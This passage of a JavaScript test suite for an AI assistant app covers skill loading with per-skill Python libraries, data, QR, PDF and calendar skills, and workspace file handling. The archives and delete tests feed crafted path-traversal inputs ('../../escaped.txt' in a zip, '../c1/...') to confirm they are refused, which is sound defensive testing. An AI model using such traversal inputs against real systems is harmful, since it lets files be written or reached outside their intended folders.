    assert.equal(triple('linux', 'x64'), 'x86_64-unknown-linux-gnu');
    assert.equal(triple('linux', 'ia32'), null);
    assert.equal(triple('freebsd', 'x64'), null);

    const s = await h.eng.call('pyStatus');
    assert.deepEqual([s.installed, s.source], [false, 'managed']);
    await assert.rejects(h.eng.call('pySetCustom', { path: '/no/such/python' }), /does not exist/);
    const own = await h.eng.call('pySetCustom', { path: process.execPath }); // any existing file counts as "yours"
    assert.deepEqual([own.installed, own.source, own.path], [true, 'custom', process.execPath]);
    const back = await h.eng.call('pySetCustom', { path: '' });
    assert.deepEqual([back.installed, back.source], [false, 'managed']);
  } finally { h.eng.shutdown(); }
});

test('a colon inside a description no longer breaks a skill header', () => {
  const ok = parseSkill('---\nname: colon-skill\ndescription: Does things: first, second and third.\n---\nBody');
  assert.equal(ok.meta.description, 'Does things: first, second and third.');
  assert.throws(() => parseSkill('---\nname: [unclosed\n---\n'), /YAML/);
});

/* ---------- loading skills: libraries per skill ---------- */
const needNet = process.env.CIEL_NET_TESTS ? false : 'set CIEL_NET_TESTS=1 (installs packages from PyPI)';

function userSkill(h, name, { reqs, script }) {
  const dir = path.join(h.root, 'src-' + name);
  fs.mkdirSync(path.join(dir, 'scripts'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'SKILL.md'), `---\nname: ${name}\ndescription: Test skill ${name}.\n---\nBody`);
  if (reqs) fs.writeFileSync(path.join(dir, 'requirements.txt'), reqs);
  fs.writeFileSync(path.join(dir, 'scripts', 'run.py'), script);
  return dir;
}

test('loading a skill installs its libraries into its own folder; other skills do not see them; unloading deletes them', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    // a tiny local wheel stands in for PyPI
    const wheels = path.join(h.root, 'wheels');
    fs.mkdirSync(wheels);
    const mk = `import zipfile\nz = zipfile.ZipFile(${JSON.stringify(path.join(wheels, 'ciel_dummy-1.0-py3-none-any.whl'))}, 'w')\n` +
      "z.writestr('ciel_dummy/__init__.py', 'VALUE = 42\\n')\n" +
      "z.writestr('ciel_dummy-1.0.dist-info/METADATA', 'Metadata-Version: 2.1\\nName: ciel-dummy\\nVersion: 1.0\\n')\n" +
      "z.writestr('ciel_dummy-1.0.dist-info/WHEEL', 'Wheel-Version: 1.0\\nGenerator: test\\nRoot-Is-Purelib: true\\nTag: py3-none-any\\n')\n" +
      "z.writestr('ciel_dummy-1.0.dist-info/RECORD', 'ciel_dummy/__init__.py,,\\nciel_dummy-1.0.dist-info/METADATA,,\\nciel_dummy-1.0.dist-info/WHEEL,,\\nciel_dummy-1.0.dist-info/RECORD,,\\n')\nz.close()";
    assert.equal(spawnSync(PY, ['-c', mk]).status, 0);
    const pipArgs = ['--no-index', '--find-links', wheels];

    await h.eng.call('skillImport', { path: userSkill(h, 'wheel-demo', { reqs: 'ciel-dummy\n', script: 'import ciel_dummy\nprint("value", ciel_dummy.VALUE)\n' }) });
    await h.eng.call('skillImport', { path: userSkill(h, 'plain-demo', { script: 'try:\n    import ciel_dummy\n    print("sees it")\nexcept ImportError:\n    print("cannot see it")\n' }) });
    const { skills, pyenv } = h.eng._test;
    const find = (n) => skills.list().find((s) => s.name === n);
    assert.equal(find('wheel-demo').loaded, false);
    assert.equal(find('plain-demo').loaded, true);

    // not loaded: its script will not run, and the message says what to do
    const early = await h.run('run_python', { script: 'skills/wheel-demo/scripts/run.py' }, approve);
    assert.match(early.text, /not loaded yet\. Call load_skill/);

    // a failed install leaves nothing behind and the skill stays unloaded
    const broken = userSkill(h, 'broken-demo', { reqs: 'ciel-no-such-package\n', script: 'print(1)\n' });
    await h.eng.call('skillImport', { path: broken });
    await assert.rejects(skills.activate('broken-demo', { pyenv, pipArgs }), /failed/);
    assert.equal(find('broken-demo').loaded, false);
    assert.ok(!fs.existsSync(path.join(h.userData, 'runtime', 'skill-packages', 'broken-demo')));

    // load it
    const events = [];
    await skills.activate('wheel-demo', { pyenv, pipArgs, emit: (p) => events.push(p.status) });
    assert.ok(events.some((e) => /Installing 1 package for wheel-demo/.test(e)));
    assert.equal(find('wheel-demo').loaded, true);
    assert.match((await h.run('run_python', { script: 'skills/wheel-demo/scripts/run.py' }, approve)).text, /value 42/);
    // another skill's script cannot import it, but code you write yourself can (all loaded skills' libraries)
    assert.match((await h.run('run_python', { script: 'skills/plain-demo/scripts/run.py' }, approve)).text, /cannot see it/);
    assert.match((await h.run('run_python', { code: 'import ciel_dummy\nprint(ciel_dummy.VALUE + 1)' }, approve)).text, /\n43/);

    // unload: libraries are deleted, the skill is gone from the model's loaded list
    await h.eng.call('skillUnload', { name: 'wheel-demo' });
    assert.ok(!fs.existsSync(path.join(h.userData, 'runtime', 'skill-packages', 'wheel-demo')));
    assert.equal(find('wheel-demo').loaded, false);
    assert.match((await h.run('run_python', { code: 'import ciel_dummy' }, approve)).text, /ModuleNotFoundError/);

    // changing a skill's requirements means it has to be loaded again
    await skills.activate('wheel-demo', { pyenv, pipArgs });
    fs.appendFileSync(path.join(h.root, 'src-wheel-demo', 'requirements.txt'), 'ciel-dummy>=0.1\n');
    await h.eng.call('skillImport', { path: path.join(h.root, 'src-wheel-demo') });
    assert.equal(find('wheel-demo').loaded, false);
  } finally { h.eng.shutdown(); }
});

test('the archives skill: list, unpack, pack, and unsafe archives are refused', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    markLoaded(h, ['archives']);
    const run = (args) => h.run('run_python', { script: 'skills/archives/scripts/archive_tool.py', args }, approve);
    await h.run('write_file', { path: 'uploads/docs/a.txt', content: 'alpha' });
    await h.run('write_file', { path: 'uploads/docs/sub/b.txt', content: 'beta' });
    assert.match((await run(['create', 'outputs/pack.zip', 'uploads/docs'])).text, /Wrote outputs\/pack\.zip \(2 files/);
    assert.match((await run(['create', 'outputs/pack.tar.gz', 'uploads/docs'])).text, /Wrote outputs\/pack\.tar\.gz \(2 files/);
    const list = (await run(['list', 'outputs/pack.zip'])).text;
    assert.match(list, /a\.txt/);
    assert.match(list, /sub\/b\.txt/);
    assert.match(list, /2 entries/);
    for (const f of ['pack.zip', 'pack.tar.gz']) {
      const out = `work/un-${f}`;
      assert.match((await run(['extract', `outputs/${f}`, '--outdir', out])).text, /Unpacked 2 file/);
      assert.equal(fs.readFileSync(h.ws(out, 'sub', 'b.txt'), 'utf8'), 'beta');
    }
    // an archive that tries to write outside its folder
    fs.writeFileSync(h.ws('uploads', 'evil.zip'), makeZip([{ name: '../../escaped.txt', data: 'boom' }]));
    const evil = await run(['extract', 'uploads/evil.zip', '--outdir', 'work/evil']);
    assert.equal(evil.ok, false);
    assert.match(evil.text, /Refusing unsafe path/);
    assert.ok(!fs.existsSync(h.ws('escaped.txt')) && !fs.existsSync(path.join(h.userData, 'escaped.txt')));
    fs.writeFileSync(h.ws('uploads', 'bad.zip'), 'not a zip');
    assert.match((await run(['list', 'uploads/bad.zip'])).text, /valid archive/);
    assert.match((await run(['list', 'uploads/x.rar'])).text, /Unsupported archive type/);
  } finally { h.eng.shutdown(); }
});

test('the new skills end to end: real install from PyPI, then run (data analysis, QR, PDF tables, calendar)', { skip: skip || needPy || needNet }, async () => {
  const h = setup({ withPython: true });
  try {
    for (const name of ['data-analysis', 'qr-codes', 'pdf-tables', 'calendar-contacts']) {
      const events = [];
      await h.eng.task('skill-load', { name }, (p) => events.push(p));
      assert.ok(events.some((e) => e.result), `${name} installed`);
      assert.equal(h.eng._test.skills.list().find((s) => s.name === name).loaded, true);
    }
    const run = (skill, script, args) => h.run('run_python', { script: `skills/${skill}/scripts/${script}`, args, timeout: 120 }, approve);
    const png = (f) => assert.deepEqual([...fs.readFileSync(h.ws(f)).subarray(0, 4)], [0x89, 0x50, 0x4e, 0x47], f);

    // data analysis
    await h.run('write_file', { path: 'uploads/sales.csv', content: 'date,region,sales,price\n2026-01-01,EU,100,2.5\n2026-01-02,US,250,3\n2026-01-03,EU,50,2.5\n2026-01-04,US,,3\n2026-01-04,US,,3\n' });
    const prof = await run('data-analysis', 'data_tool.py', ['profile', 'uploads/sales.csv']);
    assert.match(prof.text, /5 rows x 4 columns/);
    assert.match(prof.text, /- sales \[float64\] non-empty 3, missing 2/);
    assert.match(prof.text, /1 duplicate row/);
    const sum = await run('data-analysis', 'data_tool.py', ['summary', 'uploads/sales.csv', '--by', 'region', '--agg', 'sum:sales,mean:price', '--out', 'outputs/by-region.csv']);
    assert.match(sum.text, /EU\s+150\.0\s+2\.5/);
    assert.match(fs.readFileSync(h.ws('outputs', 'by-region.csv'), 'utf8'), /^region,sales_sum,price_mean\nEU,150\.0,2\.5\nUS,250\.0,3\.0/);
    assert.match((await run('data-analysis', 'data_tool.py', ['filter', 'uploads/sales.csv', '--where', "sales > 60 and region == 'US'", '--out', 'outputs/f.csv'])).text, /1 of 5 rows match/);
    assert.match((await run('data-analysis', 'data_tool.py', ['clean', 'uploads/sales.csv', '--out', 'outputs/clean.csv', '--dedupe', '--dropna'])).text, /5 rows -> 3 rows/);
    await run('data-analysis', 'data_tool.py', ['chart', 'uploads/sales.csv', '--kind', 'bar', '--x', 'region', '--y', 'sales', '--out', 'outputs/bar.png', '--title', 'Sales']);
    png('outputs/bar.png');
    await run('data-analysis', 'data_tool.py', ['chart', 'uploads/sales.csv', '--kind', 'hist', '--x', 'price', '--out', 'outputs/hist.png']);
    png('outputs/hist.png');
    assert.match((await run('data-analysis', 'data_tool.py', ['summary', 'uploads/sales.csv', '--by', 'nope'])).text, /no column "nope"\. Columns: date, region, sales, price/);
    assert.match((await run('data-analysis', 'data_tool.py', ['filter', 'uploads/sales.csv', '--where', 'bogus >', '--out', 'outputs/x.csv'])).text, /Could not use that condition/);

    // QR codes and barcodes
    assert.match((await run('qr-codes', 'qr_tool.py', ['qr', 'https://example.com', 'outputs/q.png', '--level', 'H'])).text, /Wrote outputs\/q\.png/);
    png('outputs/q.png');
    assert.match((await run('qr-codes', 'qr_tool.py', ['wifi', 'outputs/w.png', '--ssid', 'Home;Net', '--password', 'pa:ss', '--security', 'WPA'])).text, /Wrote outputs\/w\.png/);
    png('outputs/w.png');
    assert.match((await run('qr-codes', 'qr_tool.py', ['barcode', 'code128', 'ABC-12345', 'outputs/bar128.png'])).text, /Wrote .*bar128\.png \(code128: ABC-12345\)/);
    png('outputs/bar128.png');
    assert.match((await run('qr-codes', 'qr_tool.py', ['barcode', 'ean13', 'abc', 'outputs/e.png'])).text, /Cannot make that barcode/);
    assert.match((await run('qr-codes', 'qr_tool.py', ['qr', 'x'.repeat(5000), 'outputs/big.png'])).text, /too much data/);

    // PDF tables
    fs.copyFileSync(path.join(here, 'fixtures', 'table.pdf'), h.ws('uploads', 'table.pdf'));
    const prev = await run('pdf-tables', 'pdf_tables.py', ['preview', 'uploads/table.pdf']);
    assert.match(prev.text, /Page 1, table 1: 4 rows x 3 columns/);
    assert.match(prev.text, /\| Item \| Qty \| Price/);
    await run('pdf-tables', 'pdf_tables.py', ['tables', 'uploads/table.pdf', '--outdir', 'outputs/tables']);
    assert.equal(fs.readFileSync(h.ws('outputs', 'tables', 'table-p1-t1.csv'), 'utf8').replace(/\r/g, ''), 'Item,Qty,Price\nApples,3,"1,200.50"\nPears,10,2.00\nPlums,7,0.75\n');
    assert.match((await run('pdf-tables', 'pdf_tables.py', ['tables', 'uploads/table.pdf', '--outdir', 'outputs/tables', '--format', 'xlsx'])).text, /table-tables\.xlsx \(1 sheets\)/);
    fs.copyFileSync(path.join(here, 'fixtures', 'chapters.pdf'), h.ws('uploads', 'chapters.pdf'));
    assert.match((await run('pdf-tables', 'pdf_tables.py', ['preview', 'uploads/chapters.pdf'])).text, /No tables found/);

    // calendar and contacts
    const ev = await run('calendar-contacts', 'ical_tool.py', ['event', 'outputs/m.ics', '--title', 'Project review', '--start', '2026-12-21 15:00', '--duration', '90', '--tz', 'Asia/Kolkata', '--location', 'Room 4', '--reminder', '30', '--repeat', 'weekly', '--count', '3']);
    assert.match(ev.text, /Project review, 2026-12-21 15:00 to 16:30 \(Asia\/Kolkata\)/);
    const ics = fs.readFileSync(h.ws('outputs', 'm.ics'), 'utf8');
    assert.match(ics, /DTSTART;TZID=Asia\/Kolkata:20261221T150000/);
    assert.match(ics, /TRIGGER:-PT30M/);
    assert.match(ics, /RRULE:FREQ=WEEKLY;COUNT=3/);
    const back = await run('calendar-contacts', 'ical_tool.py', ['read', 'outputs/m.ics']);
    assert.match(back.text, /- Project review\n  starts: 2026-12-21 15:00:00\+05:30\n  ends:   2026-12-21 16:30:00\+05:30/);
    assert.match((await run('calendar-contacts', 'ical_tool.py', ['event', 'outputs/h.ics', '--title', 'Holiday', '--start', '2026-12-25', '--all-day'])).text, /Holiday, 2026-12-25/);
    assert.match((await run('calendar-contacts', 'ical_tool.py', ['event', 'outputs/x.ics', '--title', 'X', '--start', 'tomorrow at 3'])).text, /Could not read the date/);
    assert.match((await run('calendar-contacts', 'ical_tool.py', ['event', 'outputs/x.ics', '--title', 'X', '--start', '2026-12-21 15:00', '--tz', 'Mars/Base'])).text, /Unknown time zone/);

    await h.run('write_file', { path: 'uploads/people.csv', content: 'Name,Email,Phone,Org,Notes\nAsha Rao,asha@example.com,+91 98765 43210,"Rao, Sons & Co",x\nBen Ito,ben@example.com,,,y\n' });
    assert.match((await run('calendar-contacts', 'ical_tool.py', ['csv-to-vcf', 'uploads/people.csv', 'outputs/people.vcf'])).text, /\(2 contacts\)/);
    const vcf = fs.readFileSync(h.ws('outputs', 'people.vcf'), 'utf8');
    assert.match(vcf, /FN:Asha Rao\r\nN:Rao;Asha;;;\r\nORG:Rao\\, Sons & Co\r\nTEL;TYPE=CELL:\+91 98765 43210\r\nEMAIL;TYPE=INTERNET:asha@example\.com/);
    await run('calendar-contacts', 'ical_tool.py', ['vcf-to-csv', 'outputs/people.vcf', 'outputs/people-back.csv']);
    assert.match(fs.readFileSync(h.ws('outputs', 'people-back.csv'), 'utf8').replace(/\r/g, ''), /^name,email,phone,org\nAsha Rao,asha@example\.com,\+91 98765 43210,"Rao, Sons & Co"\nBen Ito,ben@example\.com,,\n$/);
  } finally { h.eng.shutdown(); }
});

/* ---------- Library → Files ---------- */
test('files: everything the model made or you attached is listed across chats, and deleting really removes it', { skip }, async () => {
  const h = setup();
  try {
    const as = (chatId) => (name, args, extra = {}) => h.eng.call('toolRun', { chatId, name, args, ...extra });
    const c1 = as('c1');
    const c2 = as('c2');
    await c1('write_file', { path: 'outputs/report.md', content: 'report' });
    await new Promise((r) => setTimeout(r, 15));
    await c2('write_file', { path: 'outputs/chart.csv', content: 'a,b' });
    await c2('write_file', { path: 'work/scratch.txt', content: 'scratch' });
    await h.eng.call('wsSave', { chatId: 'c1', name: 'input.pdf', b64: Buffer.from('pdf').toString('base64') });

    const all = await h.eng.call('wsAll');
    assert.deepEqual(all.map((f) => [f.chatId, f.kind, f.path]).sort(), [['c1', 'attached', 'uploads/input.pdf'], ['c1', 'created', 'outputs/report.md'], ['c2', 'created', 'outputs/chart.csv']]);
    assert.ok(all.every((f) => f.size > 0 && f.mtime > 0), 'scratch files in work/ are not listed');
    assert.equal(all[0].mtime >= all[all.length - 1].mtime, true, 'newest first');
    assert.deepEqual(await h.eng.call('wsStat', { chatId: 'c1', path: 'outputs/report.md' }), { exists: true, size: 6 });

    // deleting removes it from disk and the model can no longer see it, in any chat
    assert.equal(await h.eng.call('wsDelete', { chatId: 'c1', path: 'outputs/report.md' }), true);
    assert.ok(!fs.existsSync(h.ws('outputs', 'report.md')));
    assert.deepEqual(await h.eng.call('wsStat', { chatId: 'c1', path: 'outputs/report.md' }), { exists: false, size: 0 });
    assert.match((await c1('read_file', { path: 'outputs/report.md' })).text, /no file at/);
    assert.doesNotMatch((await c1('list_files', {})).text, /report\.md/);
    assert.equal((await h.eng.call('wsAll')).length, 2);
    await assert.rejects(h.eng.call('wsDelete', { chatId: 'c1', path: 'outputs/report.md' }), /already deleted/);

    // only outputs and uploads can be deleted this way, and only inside the workspace
    await assert.rejects(h.eng.call('wsDelete', { chatId: 'c2', path: 'work/scratch.txt' }), /already deleted/);
    await assert.rejects(h.eng.call('wsDelete', { chatId: 'c2', path: '../c1/uploads/input.pdf' }), /outside the workspace/);
    assert.ok(fs.existsSync(h.ws('uploads', 'input.pdf')));
    assert.equal((await h.eng.call('wsAll')).length, 2);
  } finally { h.eng.shutdown(); }
});

test('the archives skill: list, unpack, pack, and refuse unsafe paths', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    h.loadFor('archives');
    const py = (args) => h.run('run_python', { script: 'skills/archives/scripts/archive_tool.py', args }, approve);
    await h.run('write_file', { path: 'uploads/a.txt', content: 'alpha' });
    await h.run('write_file', { path: 'uploads/docs/b.txt', content: 'bravo' });
    assert.match((await py(['create', 'outputs/pack.zip', 'uploads/a.txt', 'uploads/docs'])).text, /Wrote outputs\/pack\.zip \(2 files/);
    const list = (await py(['list', 'outputs/pack.zip'])).text;
    assert.match(list, /a\.txt/);
    assert.match(list, /2 entries/);
    assert.match((await py(['extract', 'outputs/pack.zip', '--outdir', 'work/un'])).text, /Unpacked 2 file\(s\)/);
    assert.equal(fs.readFileSync(h.ws('work', 'un', 'a.txt'), 'utf8'), 'alpha');
    assert.equal(fs.readFileSync(h.ws('work', 'un', 'docs', 'b.txt'), 'utf8'), 'bravo');
    assert.match((await py(['create', 'outputs/pack.tar.gz', 'uploads/docs'])).text, /Wrote outputs\/pack\.tar\.gz \(1 files/);
    assert.match((await py(['list', 'outputs/pack.tar.gz'])).text, /b\.txt/);
    await py(['extract', 'outputs/pack.tar.gz', '--outdir', 'work/un2']);
    assert.equal(fs.readFileSync(h.ws('work', 'un2', 'b.txt'), 'utf8'), 'bravo');

    // a zip that tries to write outside the folder is refused, and nothing is written
    fs.writeFileSync(h.ws('uploads', 'evil.zip'), makeZip([{ name: 'ok.txt', data: 'fine' }, { name: '../../escape.txt', data: 'boom' }]));
    const evil = await py(['extract', 'uploads/evil.zip', '--outdir', 'work/evil']);
    assert.equal(evil.ok, false);
    assert.match(evil.text, /unsafe path/);
    assert.ok(!fs.existsSync(h.ws('escape.txt')) && !fs.existsSync(path.join(h.userData, 'workspaces', 'escape.txt')));
    assert.match((await py(['list', 'uploads/a.txt'])).text, /Unsupported archive type/);
    fs.writeFileSync(h.ws('uploads', 'broken.zip'), 'not a zip');
    assert.match((await py(['list', 'uploads/broken.zip'])).text, /does not look like a valid archive/);
  } finally { h.eng.shutdown(); }
});

test('loading a skill installs its libraries into its own folder; unloading removes them (offline, with a local wheel)', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    // a tiny package built by hand, so no network is needed
    const wheels = path.join(h.root, 'wheels');
    fs.mkdirSync(wheels);
    const build = spawnSync(PY, ['-c', `
import zipfile
z = zipfile.ZipFile(r"${path.join(wheels, 'ciel_dummy-1.0-py3-none-any.whl')}", "w")
z.writestr("ciel_dummy/__init__.py", "VALUE = 42\\n")
z.writestr("ciel_dummy-1.0.dist-info/METADATA", "Metadata-Version: 2.1\\nName: ciel-dummy\\nVersion: 1.0\\n")
z.writestr("ciel_dummy-1.0.dist-info/WHEEL", "Wheel-Version: 1.0\\nGenerator: test\\nRoot-Is-Purelib: true\\nTag: py3-none-any\\n")
z.writestr("ciel_dummy-1.0.dist-info/RECORD", "ciel_dummy/__init__.py,,\\nciel_dummy-1.0.dist-info/METADATA,,\\nciel_dummy-1.0.dist-info/WHEEL,,\\nciel_dummy-1.0.dist-info/RECORD,,\\n")
z.close()`], { encoding: 'utf8' });
    assert.equal(build.status, 0, build.stderr);

    const mk = (name, reqs, script) => {
      const dir = path.join(h.root, 'src-' + name);
      fs.mkdirSync(path.join(dir, 'scripts'), { recursive: true });
      fs.writeFileSync(path.join(dir, 'SKILL.md'), `---\nname: ${name}\ndescription: Test skill ${name}.\n---\nBody`);
      if (reqs) fs.writeFileSync(path.join(dir, 'requirements.txt'), reqs);
      fs.writeFileSync(path.join(dir, 'scripts', 'run.py'), script);
      return h.eng.call('skillImport', { path: dir });
    };
    await mk('uses-dummy', 'ciel-dummy\n', 'import ciel_dummy\nprint("value", ciel_dummy.VALUE)\n');
    await mk('plain', '', 'try:\n    import ciel_dummy\n    print("sees dummy")\nexcept ImportError:\n    print("isolated")\n');
    const sk = h.eng._test.skills;
    const E = (n, a) => h.eng.call(n, a);

    // not loaded yet: its script will not run, and the model is told why
    assert.equal(sk.find('uses-dummy').loaded, false);
    const early = await h.run('run_python', { script: 'skills/uses-dummy/scripts/run.py' }, approve);
    assert.match(early.text, /not loaded yet\. Call load_skill/);

    // loading installs into <app data>/runtime/skill-packages/<name>, with progress events
    const events = [];
    await sk.activate('uses-dummy', { pyenv: h.eng._test.pyenv, emit: (e) => events.push(e), pipArgs: ['--no-index', '--find-links', wheels] });
    assert.ok(events.some((e) => /Installing 1 package/.test(e.status)));
    const dir = path.join(h.userData, 'runtime', 'skill-packages', 'uses-dummy');
    assert.ok(fs.existsSync(path.join(dir, 'ciel_dummy', '__init__.py')));
    assert.equal(sk.find('uses-dummy').loaded, true);

    const ran = await h.run('run_python', { script: 'skills/uses-dummy/scripts/run.py' }, approve);
    assert.match(ran.text, /value 42/);
    // a skill's script sees only its own libraries; code you write sees all loaded ones
    await sk.setLoaded('plain', true);
    assert.match((await h.run('run_python', { script: 'skills/plain/scripts/run.py' }, approve)).text, /isolated/);
    assert.match((await h.run('run_python', { code: 'import ciel_dummy\nprint(ciel_dummy.VALUE)' }, approve)).text, /\n42/);

    // a failed install leaves nothing behind
    const bad = path.join(h.root, 'src-broken');
    fs.mkdirSync(bad);
    fs.writeFileSync(path.join(bad, 'SKILL.md'), '---\nname: broken-reqs\ndescription: x\n---\n');
    fs.writeFileSync(path.join(bad, 'requirements.txt'), 'package-that-does-not-exist-xyz\n');
    await E('skillImport', { path: bad });
    await assert.rejects(sk.activate('broken-reqs', { pyenv: h.eng._test.pyenv, pipArgs: ['--no-index', '--find-links', wheels] }), /failed/);
    assert.ok(!fs.existsSync(path.join(h.userData, 'runtime', 'skill-packages', 'broken-reqs')));
    assert.equal(sk.find('broken-reqs').loaded, false);

    // unloading deletes the libraries and the model loses access
    await E('skillUnload', { name: 'uses-dummy' });
    assert.ok(!fs.existsSync(dir));
    assert.equal(sk.find('uses-dummy').loaded, false);
    assert.match((await h.run('run_python', { script: 'skills/uses-dummy/scripts/run.py' }, approve)).text, /not loaded yet/);
    // re-importing a changed skill (a new version) drops its old libraries so they are installed again
    await sk.activate('uses-dummy', { pyenv: h.eng._test.pyenv, pipArgs: ['--no-index', '--find-links', wheels] });
    await E('skillImport', { path: path.join(h.root, 'src-uses-dummy') });
    assert.equal(sk.find('uses-dummy').loaded, false);
  } finally { h.eng.shutdown(); }
});
